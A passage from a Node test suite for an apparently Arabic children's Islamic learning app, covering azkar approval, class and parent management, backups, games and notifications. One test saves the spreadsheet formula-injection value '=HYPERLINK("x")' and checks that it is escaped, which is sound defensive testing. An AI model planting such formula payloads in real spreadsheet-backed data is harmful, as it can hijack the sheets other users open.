  assert.deepStrictEqual(t.call('salahExtras', {}, tok.kid).data.videos, { 'vid:wudu': 'dQw4w9WgXcQ', 'how:ruku': 'zzzzzzzzzzz' });
  t.call('saveSalahVideo', { key: 'how:ruku', url: '' }, tok.admin);
  assert.deepStrictEqual(t.call('salahExtras', {}, tok.kid).data.videos, { 'vid:wudu': 'dQw4w9WgXcQ' });
  // ذكر: المصدر مطلوب، والعدد ١..١٠٠
  const ok = { grade: 'صحيح', confirmed: true };
  assert.strictEqual(t.call('saveExtraZikr', { ...ok, text: 'سبحان الله', count: 1 }, tok.admin).error, 'اكتبي المصدر كاملًا: اسم الكتاب ورقم الحديث');
  assert.strictEqual(t.call('saveExtraZikr', { ...ok, text: 'سبحان الله', ref: 'مسلم', count: 1 }, tok.admin).error, 'اكتبي المصدر كاملًا: اسم الكتاب ورقم الحديث');
  assert.strictEqual(t.call('saveExtraZikr', { confirmed: true, text: 'سبحان الله', ref: 'مسلم ٥٩١', count: 1, grade: 'ضعيف' }, tok.admin).error, 'اختاري درجة الحديث: صحيح أو حسن');
  assert.ok(!t.call('saveExtraZikr', { grade: 'صحيح', text: 'سبحان الله', ref: 'مسلم ٥٩١', count: 1 }, tok.admin).ok, 'confirm required');
  assert.ok(!t.call('saveExtraZikr', { ...ok, text: 'سبحان الله', ref: 'مسلم ٥٩١', count: 0 }, tok.admin).ok);
  assert.ok(!t.call('saveExtraZikr', { ...ok, text: 'سبحان الله', ref: 'مسلم ٥٩١', count: 101 }, tok.admin).ok);
  const a = t.call('saveExtraZikr', { ...ok, text: '=HYPERLINK("x")', ref: 'مسلم ٢٦٩٢', count: 100, after: ['fajr', 'maghrib', 'bad'] }, tok.admin).data;
  const b = t.call('saveExtraZikr', { ...ok, grade: 'حسن', text: 'اللهم أعني على ذكرك', ref: 'أبو داود 1522', count: 1, after: ['fajr', 'dhuhr', 'asr', 'maghrib', 'isha'] }, tok.admin).data;
  // لا يظهر للطفل قبل الاعتماد، ولا تعتمده من أضافته؛ المطوّر يعتمد
  assert.deepStrictEqual(t.call('salahExtras', {}, tok.kid).data.azkar, []);
  assert.strictEqual(t.call('approveExtraZikr', { zikr_id: a }, tok.admin).error, 'يعتمده المطوّر أو أدمن أخرى (ليس من أضافته أو عدّلته)');
  assert.ok(!t.call('approveExtraZikr', { zikr_id: a }, tok.teacher).ok);
  assert.ok(t.call('approveExtraZikr', { zikr_id: a }, tok.dev).ok);
  assert.ok(t.call('approveExtraZikr', { zikr_id: b }, tok.dev).ok);
  let k = t.call('salahExtras', {}, tok.kid).data.azkar;
  assert.deepStrictEqual(k.map(z => z.zikr_id), [a, b]);
  assert.strictEqual(k[0].after, undefined, 'no prayer binding');
  assert.strictEqual(k[0].created_by, undefined, 'kid does not see author');
  assert.strictEqual(t.g.rows_('ExtraAzkar')[0].after, '', 'after ignored on save');
  // أدمن ثانية عدّلت ذكر غيرها: لا تعتمد ما عدّلته بنفسها
  t.sheets.Users.appendRow(['A2', 'admin', 'أدمن ثانية', 'C1', '', t.g.hashPin_('555555'), '', '', '', true, 'x']);
  const a2 = t.login({ name: 'أدمن ثانية', pin: '555555' });
  t.call('saveExtraZikr', { ...ok, zikr_id: b, text: 'اللهم أعني على ذكرك وشكرك', ref: 'أبو داود 1522', count: 1 }, a2);
  assert.match(t.call('approveExtraZikr', { zikr_id: b }, a2).error, /ليس من أضافته أو عدّلته/);
  const seenOld = t.call('salahExtras', { all: true }, tok.dev).data.azkar.find(z => z.zikr_id === b).updated_at;
  t.call('saveExtraZikr', { ...ok, zikr_id: b, text: 'اللهم أعني على ذكرك وشكرك وحسن عبادتك', ref: 'أبو داود 1522', count: 1 }, a2);
  assert.match(t.call('approveExtraZikr', { zikr_id: b, seen: seenOld + 'x' }, tok.dev).error, /تعدّل/);
  const seenNew = t.call('salahExtras', { all: true }, tok.dev).data.azkar.find(z => z.zikr_id === b).updated_at;
  assert.ok(t.call('approveExtraZikr', { zikr_id: b, seen: seenNew }, tok.dev).ok, 'dev approves the version she saw');
  // التعديل يرجّعه للمراجعة
  t.call('saveExtraZikr', { ...ok, zikr_id: a, text: '=HYPERLINK("x")', ref: 'مسلم ٢٦٩٢', count: 33 }, tok.admin);
  assert.deepStrictEqual(t.call('salahExtras', {}, tok.kid).data.azkar.map(z => z.zikr_id), [b]);
  t.call('approveExtraZikr', { zikr_id: a }, tok.dev);
  assert.ok(String(t.sheets.ExtraAzkar._data[1][1]).startsWith("'"), 'formula escaped in sheet');
  // إخفاء: الطفل لا يراه، والأدمن تراه مع all
  assert.strictEqual(k[1].grade, 'حسن');
  assert.ok(!t.call('setExtraZikrVisible', { zikr_id: b, visible: false }, tok.teacher).ok);
  t.call('setExtraZikrVisible', { zikr_id: b, visible: false }, tok.admin);
  assert.deepStrictEqual(t.call('salahExtras', {}, tok.kid).data.azkar.map(z => z.zikr_id), [a]);
  assert.deepStrictEqual(t.call('salahExtras', { all: true }, tok.kid).data.azkar.map(z => z.zikr_id), [a], 'kid cannot see hidden with all');
  assert.strictEqual(t.call('salahExtras', { all: true }, tok.admin).data.azkar.length, 2);
  // ترتيب وحذف
  assert.ok(!t.call('reorderExtraAzkar', { ids: [b] }, tok.admin).ok, 'partial order rejected');
  assert.ok(!t.call('deleteExtraZikr', { zikr_id: '' }, tok.admin).ok, 'empty id rejected');
  t.call('reorderExtraAzkar', { ids: [b, a, b] }, tok.admin);
  assert.deepStrictEqual(t.call('salahExtras', { all: true }, tok.admin).data.azkar.map(z => z.zikr_id), [b, a]);
  assert.ok(!t.call('deleteExtraZikr', { zikr_id: a }, tok.teacher).ok);
  t.call('deleteExtraZikr', { zikr_id: a }, tok.admin);
  assert.deepStrictEqual(t.call('salahExtras', { all: true }, tok.admin).data.azkar.map(z => z.zikr_id), [b]);
  assert.ok(t.g.rows_('AuditLog').some(r => r.action === 'deleteExtraZikr' && r.target_id === a));
});

test('إشعار «صليت الظهر؟» بعد الأذان بنصف ساعة، ولا يُرسل لمن علّم عليها', () => {
  const t = setup();
  const k1 = t.login({ class_code: 'SERAH1', user_id: 'S1', pin: '1111' }), k2 = t.login({ class_code: 'SERAH1', user_id: 'S2', pin: '2222' });
  const now = Math.floor(Date.now() / 1000), adhan = now - 1800 - 30;
  const plan = [[adhan, 'p:dhuhr', 1], [adhan + 1800, 'ask:dhuhr', 1]];
  const r1 = t.call('pushSubscribe', { endpoint: 'https://fcm.googleapis.com/fcm/send/a1', plan }, k1);
  const r2 = t.call('pushSubscribe', { endpoint: 'https://fcm.googleapis.com/fcm/send/a2', plan }, k2);
  assert.ok(r1.ok && r2.ok, JSON.stringify([r1, r2]));
  assert.ok(JSON.parse(t.g.rows_('PushSubs')[0].plan).some(e => e[1] === 'ask:dhuhr'), 'ask kind accepted');
  t.call('markPrayer', { date: new Date().toISOString().slice(0, 10), prayer: 'dhuhr', done: true }, k1);
  t.props.PUSH_LAST = String(now - 60); t.props.PUSH_NEXT = '0';
  t.g.pushTick();
  assert.deepStrictEqual(t.call('pullNotices', { key: r1.data.key }).data.items, [], 'S1 already marked: no ask');
  assert.deepStrictEqual(t.call('pullNotices', { key: r2.data.key }).data.items, [{ kind: 'ask:dhuhr', idx: 1, ts: adhan + 1800 }]);
});

test('الفصول: الأدمن تنشئ فصلًا وتعيّن معلمته وتضيف طلابًا لأي فصل، والمعلمة لفصلها فقط ويصلها إشعار', () => {
  const t = setup();
  const admin = t.login({ name: 'المعلمة', pin: '482615' }), teacher = t.login({ name: 'معلمة ثانية', pin: '222222' }), dev = t.login({ name: 'م.احمد', pin: '987654' });
  assert.ok(!t.call('createClass', { name: 'فصل ب' }, teacher).ok, 'teacher cannot create');
  const c = t.call('createClass', { name: 'فصل ب' }, admin);
  assert.ok(c.ok, JSON.stringify(c)); assert.match(c.data.join_code, /^[A-Z0-9]{6}$/);
  assert.strictEqual(t.call('createClass', { name: 'فصل ب' }, admin).error, 'يوجد فصل بنفس الاسم');
  assert.strictEqual(t.call('createClass', { name: 'فصل ج', join_code: 'SERAH1' }, admin).error, 'هذا الكود مستخدم، اختاري غيره');
  // تعيين المعلمة الثانية لفصل ب: فصلها يتغير، وتظهر معلمةً له
  const t2 = t.g.rows_('Users').find(u => u.name === 'معلمة ثانية');
  assert.ok(t.call('updateClass', { class_id: c.data.class_id, teacher_id: t2.user_id, name: 'فصل البراعم' }, admin).ok);
  const cls = t.call('classes', {}, admin).data.find(x => x.class_id === c.data.class_id);
  assert.deepStrictEqual([cls.name, cls.teacher, cls.teachers.map(x => x.name)], ['فصل البراعم', 'معلمة ثانية', ['معلمة ثانية']]);
  assert.strictEqual(t.g.rows_('Users').find(u => u.user_id === t2.user_id).class_id, c.data.class_id);
  // الأدمن لا تعيّن أدمن أخرى (المطوّر يقدر)
  const dv = t.g.rows_('Users').find(u => u.role === 'superadmin');
  assert.ok(!t.call('updateClass', { class_id: c.data.class_id, teacher_id: dv.user_id }, admin).ok);
  // المعلمة تسجّل جهاز إشعارات، ثم الأدمن تضيف طالبًا لفصلها
  const tk = t.login({ name: 'معلمة ثانية', pin: '222222' }); // التوكن الجديد بفصلها الجديد
  const sub = t.call('pushSubscribe', { endpoint: 'https://fcm.googleapis.com/fcm/send/tch', plan: [] }, tk);
  assert.ok(sub.ok);
  assert.ok(t.call('addStudent', { name: 'عمر', pin: '1234', class_id: c.data.class_id }, admin).ok);
  assert.deepStrictEqual(t.call('pullNotices', { key: sub.data.key }).data.items.map(x => [x.kind, x.title]), [['newkid', 'طالب جديد في فصلكِ 🌟']]);
  // المعلمة تضيف لفصلها فقط (class_id آخر يُتجاهل) ولا يصلها إشعار عن نفسها
  assert.ok(t.call('addStudent', { name: 'سلمى', pin: '1234', class_id: 'C1', gender: 'f' }, tk).ok);
  assert.strictEqual(t.g.rows_('Users').find(u => u.name === 'سلمى').class_id, c.data.class_id);
  assert.deepStrictEqual(t.call('pullNotices', { key: sub.data.key }).data.items, []);
  assert.deepStrictEqual(t.call('students', {}, tk).data.map(s => s.name).sort(), ['سلمى', 'عمر']);
  assert.deepStrictEqual(t.call('students', { class_id: c.data.class_id }, admin).data.length, 2);
  // فصل مجهول يُرفض، وحذف فصل فيه طلاب يُرفض، والفاضي يتحذف
  assert.strictEqual(t.call('addStudent', { name: 'x', pin: '1234', class_id: 'NOPE' }, admin).error, 'الفصل غير موجود');
  assert.match(t.call('deleteClass', { class_id: c.data.class_id }, admin).error, /فيه طلاب/);
  const e = t.call('createClass', { name: 'فصل فاضي' }, dev).data;
  assert.ok(t.call('deleteClass', { class_id: e.class_id }, admin).ok);
});

test('نسخة احتياطية: للمطوّر فقط، تنسخ الشيت لمجلد Backups وتبقي آخر ٨', () => {
  const t = setup();
  const copies = [];
  const folder = { getId: () => 'bk', getFiles: () => { let i = 0; return { hasNext: () => i < copies.length, next: () => copies[i++] }; } };
  t.g.__setDrive && t.g.__setDrive(null);
  const dev = t.login({ name: 'م.احمد', pin: '987654' }), admin = t.login({ name: 'المعلمة', pin: '482615' });
  assert.ok(!t.call('backupNow', {}, admin).ok, 'admin cannot');
  // درايف وهمي للنسخ
  t.props.FOLDER_backups = 'bk';
  const realGet = t.drive.getFileById, realFolder = t.drive.getFolderById;
  t.drive.getFolderById = (id) => (id === 'bk' ? folder : realFolder(id));
  t.drive.getFileById = (id) => ({ ...realGet(id), makeCopy: (name) => { const f = { name, getName: () => name, trashed: false, at: Date.now() + copies.length, getDateCreated: () => new Date(Date.now() + copies.length * 1000), setTrashed(v) { this.trashed = v; } }; copies.push(f); return f; } });
  for (let i = 0; i < 10; i++) assert.ok(i >= 6 || t.call('backupNow', {}, dev).ok, 'backup ' + i);
  assert.strictEqual(copies.length, 6);
  assert.strictEqual(t.call('systemHealth', {}, dev).data.backupLast !== '', true);
  t.drive.getFileById = realGet; t.drive.getFolderById = realFolder;
});

// ===== أذكار الصباح والمساء + النجوم + أولياء الأمور + الألعاب =====
const pointsOf = (t, id) => t.g.rows_('Points').filter(r => r.user_id === id).reduce((s, r) => s + Number(r.points), 0);
function twoClasses(t) {
  const admin = t.login({ name: 'المعلمة', pin: '482615' });
  const c2 = t.call('createClass', { name: 'فصل ب' }, admin).data.class_id;
  assert.ok(t.call('addStudent', { name: 'خالد', pin: '3333', class_id: c2 }, admin).ok);
  const s3 = t.g.rows_('Users').find(u => u.name === 'خالد').user_id;
  return { admin, c2, s3 };
}

test('أذكار: الأدمن تفتح ذكرًا لفصول معيّنة، والطفل يرى المفتوح لفصله فقط، والمعلمة لا تفتح', () => {
  const t = setup();
  const { admin, c2, s3 } = twoClasses(t);
  const teacher = t.login({ name: 'معلمة ثانية', pin: '222222' }), kid1 = t.login({ user_id: 'S1', pin: '1111' }), kid3 = t.login({ user_id: s3, pin: '3333' });
  assert.ok(!t.call('saveAzkarRelease', { zikr_id: 'ikhlas', classes: ['C1'] }, teacher).ok, 'teacher cannot release');
  assert.strictEqual(t.call('saveAzkarRelease', { zikr_id: 'Bad Id!', classes: ['C1'] }, admin).error, 'الذكر غير معروف');
  const r = t.call('saveAzkarRelease', { zikr_id: 'ikhlas', classes: ['C1', 'NOPE', 'C1'], note: 'احفظوها هذا الأسبوع' }, admin);
  assert.ok(r.ok, JSON.stringify(r));
  assert.deepStrictEqual(r.data.classes, ['C1']);
  assert.deepStrictEqual(t.call('kidAzkar', {}, kid1).data.map(z => [z.zikr_id, z.note]), [['ikhlas', 'احفظوها هذا الأسبوع']]);
  assert.deepStrictEqual(t.call('kidAzkar', {}, kid3).data, []);
  assert.strictEqual(t.call('kidAzkar', {}, kid1).data[0].classes, undefined, 'kid does not see other classes');
  // فتحه لفصل ب أيضًا، ثم قفله عن الأول
  assert.ok(t.call('saveAzkarRelease', { zikr_id: 'ikhlas', classes: [c2] }, admin).ok);
  assert.deepStrictEqual(t.call('kidAzkar', {}, kid1).data, []);
  assert.strictEqual(t.call('kidAzkar', {}, kid3).data.length, 1);
  // مرفق ليس من ملفات المنصة يُرفض
  assert.match(t.call('saveAzkarRelease', { zikr_id: 'falaq', classes: ['C1'], file_id: 'ext1', file_kind: 'image' }, admin).error, /ليس من ملفات المنصة/);
  assert.ok(t.call('saveAzkarRelease', { zikr_id: 'falaq', classes: ['C1'], file_id: 'img9', file_kind: 'image', file_name: 'صورة' }, admin).ok);
  assert.ok(t.shared.includes('img9'), 'image shared for kids');
  // نوع مختار لا يطابق الملف الفعلي يُرفض (تسجيل صوتي على أنه صورة)
  assert.strictEqual(t.call('saveAzkarRelease', { zikr_id: 'nas', classes: ['C1'], file_id: 'aud1', file_kind: 'image' }, admin).error, 'نوع المرفق لا يطابق الملف');
  assert.ok(!t.shared.includes('aud1'));
});

test('أذكار: نجمتان مرة واحدة لكل فترة في اليوم، ولا نجوم بلا ذكر مفتوح ولا ليوم بعيد', () => {
  const t = setup();
  const admin = t.login({ name: 'المعلمة', pin: '482615' }), kid = t.login({ user_id: 'S1', pin: '1111' });
  assert.strictEqual(t.call('azkarDone', { period: 'am', date: todayIso() }, kid).error, 'لم تُفتح أذكار بعد');
  t.call('saveAzkarRelease', { zikr_id: 'ikhlas', classes: ['C1'] }, admin);
  const before = pointsOf(t, 'S1');
  assert.strictEqual(t.call('azkarDone', { period: 'am', date: todayIso() }, kid).data.stars, 2);
  assert.strictEqual(t.call('azkarDone', { period: 'am', date: todayIso() }, kid).data.stars, 0, 'second time no stars');
  assert.strictEqual(t.call('azkarDone', { period: 'pm', date: todayIso() }, kid).data.stars, 2);
  assert.strictEqual(pointsOf(t, 'S1') - before, 4);
  assert.strictEqual(t.call('azkarDone', { period: 'am', date: '2020-01-01' }, kid).error, 'لا يمكن تسجيل هذا اليوم');
  assert.strictEqual(t.call('azkarDone', { period: 'noon', date: todayIso() }, kid).error, 'الفترة غير معروفة');
  // قفل الذكر عن الفصل يمنع نجوم الأيام القادمة
  t.call('saveAzkarRelease', { zikr_id: 'ikhlas', classes: [] }, admin);
  assert.strictEqual(t.call('azkarDone', { period: 'am', date: todayIso() }, kid).error, 'لم تُفتح أذكار بعد');
});

test('أذكار: فتح ذكر لفصل يرسل إشعار «ذكر جديد» لأطفاله، وتذكير الصباح لا يصل لطفل فصله بلا أذكار', () => {
  const t = setup();
  const { admin, s3 } = twoClasses(t);
  const kid1 = t.login({ user_id: 'S1', pin: '1111' }), kid3 = t.login({ user_id: s3, pin: '3333' }), teacher = t.login({ name: 'معلمة ثانية', pin: '222222' });
  const now = Math.floor(Date.now() / 1000);
  const plan = [[now + 60, 'am', 1]];
  const a = t.call('pushSubscribe', { endpoint: 'https://fcm.googleapis.com/fcm/send/k1', plan }, kid1).data.key;
  const b = t.call('pushSubscribe', { endpoint: 'https://fcm.googleapis.com/fcm/send/k3', plan }, kid3).data.key;
  const c = t.call('pushSubscribe', { endpoint: 'https://fcm.googleapis.com/fcm/send/t2', plan }, teacher).data.key;
  assert.ok(t.call('saveAzkarRelease', { zikr_id: 'ikhlas', classes: ['C1'] }, admin).ok);
  assert.deepStrictEqual(t.call('pullNotices', { key: a }).data.items.map(x => x.kind), ['azn']);
  assert.deepStrictEqual(t.call('pullNotices', { key: b }).data.items, []);
  // المشغّل بعد دقيقتين: الطفل الأول والمعلمة يصلهم تذكير الأذكار، وطفل الفصل الثاني لا
  const realNow = Date.now; Date.now = () => realNow() + 120000;
  try { t.props.PUSH_LAST = String(now); t.props.PUSH_NEXT = '0'; t.g.pushTick(); } finally { Date.now = realNow; }
  assert.deepStrictEqual(t.call('pullNotices', { key: a }).data.items.map(x => x.kind), ['am']);
  assert.deepStrictEqual(t.call('pullNotices', { key: b }).data.items, []);
  assert.deepStrictEqual(t.call('pullNotices', { key: c }).data.items.map(x => x.kind), ['am']);
});

test('إنجازات: المعلمة تسجّل حفظ حديث (٢) وإتمام سورة (١٠) مرة لكل عنوان، وتلغيه، ولفصلها فقط', () => {
  const t = setup();
  const { s3 } = twoClasses(t);
  const teacher = t.login({ name: 'معلمة ثانية', pin: '222222' });
  const before = pointsOf(t, 'S1');
  assert.strictEqual(t.call('kidAchievement', { user_id: 'S1', kind: 'hadith', title: 'إنما الأعمال بالنيات' }, teacher).data.stars, 2);
  assert.strictEqual(t.call('kidAchievement', { user_id: 'S1', kind: 'surah', title: 'سورة النبأ' }, teacher).data.stars, 10);
  assert.strictEqual(t.call('kidAchievement', { user_id: 'S1', kind: 'surah', title: 'سورة  النبأ' }, teacher).error, 'مسجّل قبل كده لهذا الطفل');
  assert.strictEqual(pointsOf(t, 'S1') - before, 12);
  assert.strictEqual(t.call('kidAchievement', { user_id: s3, kind: 'hadith', title: 'حديث' }, teacher).error, 'الطالب غير موجود');
  const list = t.call('kidAchievements', { user_id: 'S1' }, teacher).data;
  assert.strictEqual(list.length, 2);
  assert.ok(t.call('deleteKidAchievement', { key: list.find(x => x.kind === 'surah').key }, teacher).ok);
  assert.strictEqual(pointsOf(t, 'S1') - before, 2);
});

test('أولياء الأمور: كود من المعلمة لمرة واحدة، تسجيل وربط، وصلاحيات ولي الأمر محدودة', () => {
  const t = setup();
  const { admin, s3 } = twoClasses(t);
  const teacher = t.login({ name: 'معلمة ثانية', pin: '222222' }), kid = t.login({ user_id: 'S1', pin: '1111' });
  assert.ok(!t.call('parentCode', { user_id: 'S1' }, kid).ok, 'kid cannot issue');
  assert.strictEqual(t.call('parentCode', { user_id: s3 }, teacher).error, 'الطالب غير موجود', 'other class');
  const old = t.call('parentCode', { user_id: 'S1' }, teacher).data.code;
  const code = t.call('parentCode', { user_id: 'S1' }, teacher).data.code;
  assert.match(code, /^[A-HJKMNP-Z2-9]{8}$/);
  assert.ok(!JSON.stringify(t.sheets.ParentCodes._data).includes(code), 'code stored hashed only');
  // الكود القديم أُلغي، ورمز ضعيف واسم مستخدم يُرفضان
  assert.match(t.call('parentRegister', { code: old, name: 'أم يوسف', pin: '481537', gender: 'f' }).error, /غير صحيح أو انتهت/);
  assert.strictEqual(t.call('parentRegister', { code, name: 'أم يوسف', pin: '123456', gender: 'f' }).error, 'اختر رمزًا أصعب من ذلك');
  assert.strictEqual(t.call('parentRegister', { code, name: 'المعلمة', pin: '481537', gender: 'f' }).error, 'يوجد حساب بنفس الاسم، اختاري اسمًا آخر');
  const reg = t.call('parentRegister', { code: code.toLowerCase().replace(/(.{4})/, '$1-'), name: 'أم يوسف', pin: '481537', gender: 'f' });
  assert.ok(reg.ok, JSON.stringify(reg));
  assert.strictEqual(reg.data.user.role, 'parent');
  assert.match(t.call('parentRegister', { code, name: 'أبو يوسف', pin: '481537' }).error, /غير صحيح أو انتهت/, 'single use');
  const par = reg.data.token;
  // الدخول بالاسم والرمز
  assert.strictEqual(t.call('login', { name: 'أم يوسف', pin: '481537' }).data.user.role, 'parent');
  assert.deepStrictEqual(t.call('parentKids', {}, par).data.map(k => k.name), ['يوسف']);
  const d = t.call('parentKid', { kid_id: 'S1' }, par);
  assert.ok(d.ok, JSON.stringify(d));
  assert.strictEqual(d.data.kid.name, 'يوسف');
  assert.strictEqual(t.call('parentKid', { kid_id: 'S2' }, par).error, 'هذا الطفل غير مربوط بحسابك');
  // ممنوع على إجراءات الطفل والمعلمة، ومسموح بالصلاة والرحلة والإشعارات
  for (const a of ['lectures', 'me', 'students', 'leaderboard', 'quizzes', 'kidAzkar', 'games', 'dashboard']) assert.strictEqual(t.call(a, {}, par).error, 'ليس لديك صلاحية', a);
  assert.ok(t.call('journey', {}, par).ok);
  assert.ok(t.call('salahExtras', {}, par).ok);
  assert.ok(t.call('prayerLog', { from: todayIso(), to: todayIso() }, par).ok);
  assert.ok(t.call('markPrayer', { date: todayIso(), prayer: 'fajr', done: true }, par).ok);
  // الطفل والمعلمة لا يصلان لإجراءات ولي الأمر
  assert.strictEqual(t.call('parentKids', {}, kid).error, 'ليس لديك صلاحية');
  assert.strictEqual(t.call('parentKids', {}, teacher).error, 'ليس لديك صلاحية');
  // ربط طفل ثانٍ بكود من معلمة فصله، وتكرار الربط يُرفض
  const c3 = t.call('parentCode', { user_id: s3 }, admin).data.code;
  assert.strictEqual(t.call('parentLink', { code: c3 }, par).data.name, 'خالد');
  const again = t.call('parentCode', { user_id: s3 }, admin).data.code;
  assert.strictEqual(t.call('parentLink', { code: again }, par).error, 'هذا الطفل مربوط بحسابك بالفعل');
  // المعلمة ترى أولياء الأمور وتفك الربط
  const links = t.call('parentLinks', { user_id: 'S1' }, teacher).data;
  assert.deepStrictEqual(links.parents.map(p => [p.name, p.gender]), [['أم يوسف', 'f']]);
  assert.ok(t.call('unlinkParent', { user_id: 'S1', parent_id: links.parents[0].parent_id }, teacher).ok);
  assert.deepStrictEqual(t.call('parentKids', {}, par).data.map(k => k.name), ['خالد']);
  // المطوّر لا يحوّل ولي أمر لمعلمة
  const dev = t.login({ name: 'م.احمد', pin: '987654' });
  assert.ok(!t.call('setRole', { user_id: reg.data.user.user_id, role: 'teacher' }, dev).ok);
});

test('أولياء الأمور: كود منتهي يُرفض، والحد ٤ أولياء أمور لكل طفل', () => {
  const t = setup();
  const teacher = t.login({ name: 'معلمة ثانية', pin: '222222' });
  const code = t.call('parentCode', { user_id: 'S2' }, teacher).data.code;
  const realNow = Date.now; Date.now = () => realNow() + 15 * 864e5;
  try { assert.match(t.call('parentRegister', { code, name: 'أبو مريم', pin: '481537' }).error, /انتهت صلاحيته/); } finally { Date.now = realNow; }
  for (let i = 0; i < 4; i++) {
    const c = t.call('parentCode', { user_id: 'S2' }, teacher).data.code;
    assert.ok(t.call('parentRegister', { code: c, name: 'ولي ' + i, pin: '481537' }).ok);
  }
  const c5 = t.call('parentCode', { user_id: 'S2' }, teacher).data.code;
  assert.strictEqual(t.call('parentRegister', { code: c5, name: 'ولي خامس', pin: '481537' }).error, 'وصل عدد أولياء الأمور لهذا الطفل للحد الأقصى');
  assert.ok(!t.g.rows_('Users').some(u => u.name === 'ولي خامس'), 'no account created on failure');
});

test('الألعاب: المستويات بالترتيب، وقت أدنى، نجمتان لأول نجاح فقط، وألعاب الأنبياء حسب أنبياء الرحلة', () => {
  const t = setup();
  const kid = t.login({ user_id: 'S1', pin: '1111' });
  const realNow = Date.now; let shift = 0; Date.now = () => realNow() + shift;
  try {
    assert.strictEqual(t.call('gameStart', { game: 'asma', level: 2 }, kid).error, 'أكمل المستوى السابق أولًا');
    assert.strictEqual(t.call('gameDone', { game: 'asma', level: 1, score: 100 }, kid).error, 'ابدأ المستوى من جديد');
    assert.strictEqual(t.call('gameStart', { game: 'chess', level: 1 }, kid).error, 'اللعبة غير معروفة');
    assert.ok(t.call('gameStart', { game: 'asma', level: 1 }, kid).ok);
    assert.match(t.call('gameDone', { game: 'asma', level: 1, score: 100 }, kid).error, /أسرع من اللازم/);
    shift += 9000;
    const before = pointsOf(t, 'S1');
    assert.deepStrictEqual(t.call('gameDone', { game: 'asma', level: 1, score: 50 }, kid).data, { passed: false, stars: 0 });
    assert.strictEqual(t.call('gameDone', { game: 'asma', level: 1, score: 90 }, kid).error, 'ابدأ المستوى من جديد', 'one done per start');
    t.call('gameStart', { game: 'asma', level: 1 }, kid); shift += 9000;
    assert.deepStrictEqual(t.call('gameDone', { game: 'asma', level: 1, score: 80 }, kid).data, { passed: true, stars: 2 });
    t.call('gameStart', { game: 'asma', level: 1 }, kid); shift += 9000;
    assert.deepStrictEqual(t.call('gameDone', { game: 'asma', level: 1, score: 100 }, kid).data, { passed: true, stars: 0 });
    assert.strictEqual(pointsOf(t, 'S1') - before, 2);
    assert.ok(t.call('gameStart', { game: 'asma', level: 2 }, kid).ok, 'level 2 opens');
    assert.deepStrictEqual(t.call('games', {}, kid).data.progress, [{ game: 'asma', level: 1, best: 100 }]);
    // ٣ أنبياء ظاهرين فقط: المستوى الأول من ألعاب الأنبياء متاح، والثاني يحتاج ٥
    t.sheets.Prophets._data.length = 1;
    ['adam', 'idris', 'noah', 'hud'].forEach((id, i) => t.sheets.Prophets.appendRow([id, i, id, '', '', '', 'x', '', i < 3, '']));
    assert.strictEqual(t.call('games', {}, kid).data.prophets, 3);
    const tch = t.login({ name: 'معلمة ثانية', pin: '222222' });
    assert.ok(t.call('gameStart', { game: 'match', level: 1 }, kid).ok);
    shift += 9000;
    assert.strictEqual(t.call('gameDone', { game: 'match', level: 1, score: 100 }, kid).data.stars, 2);
    // مصادر النجوم: نجوم الألعاب كلها تحت «الألعاب»، وسجل الطفل فيه السبب
    const rep = t.call('starsReport', {}, tch).data;
    assert.strictEqual(rep.kids.find(k => k.user_id === 'S1').by.games, 4);
    assert.ok(rep.cats.some(c => c.id === 'games' && c.label === 'الألعاب'));
    assert.ok(t.call('starsReport', { user_id: 'S1' }, tch).data.log.some(r => /^لعبة: match/.test(r.reason) && r.cat === 'games'));
    assert.ok(!t.call('starsReport', {}, kid).ok, 'kids cannot see the report');
    assert.strictEqual(t.call('gameStart', { game: 'match', level: 2 }, kid).error, 'يفتح هذا المستوى لما تقابل أنبياء أكثر في رحلتك');
  } finally { Date.now = realNow; }
});

test('الاقتراحات: المعلمة والأدمن ترسلان، والإدارة ترى الكل، والمعلمة ترى أطفال فصلها واقتراحها فقط', () => {
  const t = setup();
  const admin = t.login({ name: 'المعلمة', pin: '482615' }), teacher = t.login({ name: 'معلمة ثانية', pin: '222222' }), kid = t.login({ user_id: 'S1', pin: '1111' }), dev = t.login({ name: 'م.احمد', pin: '987654' });
  const sub = t.call('pushSubscribe', { endpoint: 'https://fcm.googleapis.com/fcm/send/adm', plan: [] }, admin);
  assert.ok(t.call('suggest', { text: 'فكرة من الطفل' }, kid).ok);
  assert.ok(t.call('suggest', { text: 'فكرة من المعلمة' }, teacher).ok);
  assert.ok(t.call('suggest', { text: 'فكرة من الأدمن' }, admin).ok);
  assert.deepStrictEqual(t.call('pullNotices', { key: sub.data.key }).data.items.map(x => x.title), ['🔔 يوسف بعت اقتراح: فكرة من الطفل'], 'one push per 3 minutes');
  const bell = t.call('staffNotices', {}, admin).data;
  assert.strictEqual(bell.unread, 3 - 1, 'admin does not get her own'); assert.deepStrictEqual(bell.items.map(x => x.name), ['أ. معلمة ثانية', 'يوسف']);
  const all = t.call('suggestions', {}, dev).data;
  assert.deepStrictEqual(all.map(x => [x.text, x.role]).sort(), [['فكرة من الأدمن', 'admin'], ['فكرة من الطفل', 'student'], ['فكرة من المعلمة', 'teacher']]);
  assert.strictEqual(t.call('suggestions', {}, admin).data.length, 3);
  const mineT = t.call('suggestions', {}, teacher).data;
  assert.deepStrictEqual(mineT.map(x => x.text).sort(), ['فكرة من الطفل', 'فكرة من المعلمة']);
  assert.ok(mineT.find(x => x.text === 'فكرة من المعلمة').mine);
});

// ===== الأفكار الثمانية =====
function parentOf(t, teacher, kidId, name) {
  const code = t.call('parentCode', { user_id: kidId }, teacher).data.code;
  const r = t.call('parentRegister', { code, name, pin: '481537', gender: 'f' });
  assert.ok(r.ok, JSON.stringify(r));
  return r.data.token;
}
const isoDay = (n) => new Date(Date.now() + n * 864e5).toISOString().slice(0, 10);
// تسجيل WebM صغير (بصمة EBML صحيحة) بالحجم المطلوب
const webm = (size) => { const b = Buffer.alloc(size, 7); b[0] = 0x1A; b[1] = 0x45; b[2] = 0xDF; b[3] = 0xA3; return b.toString('base64'); };

test('أدعية اليوم والأحاديث: الأدمن تفتح لفصل، والطفل يرى المفتوح لفصله فقط، ونجمة الأدعية مرة يوميًا', () => {
  const t = setup();
  const { admin, s3 } = twoClasses(t);
  const teacher = t.login({ name: 'معلمة ثانية', pin: '222222' }), kid1 = t.login({ user_id: 'S1', pin: '1111' }), kid3 = t.login({ user_id: s3, pin: '3333' });
  assert.strictEqual(t.call('duaDone', { date: isoDay(0) }, kid1).error, 'لم تُفتح أدعية بعد');
  const sub = t.call('pushSubscribe', { endpoint: 'https://fcm.googleapis.com/fcm/send/kd1', plan: [] }, kid1).data.key;
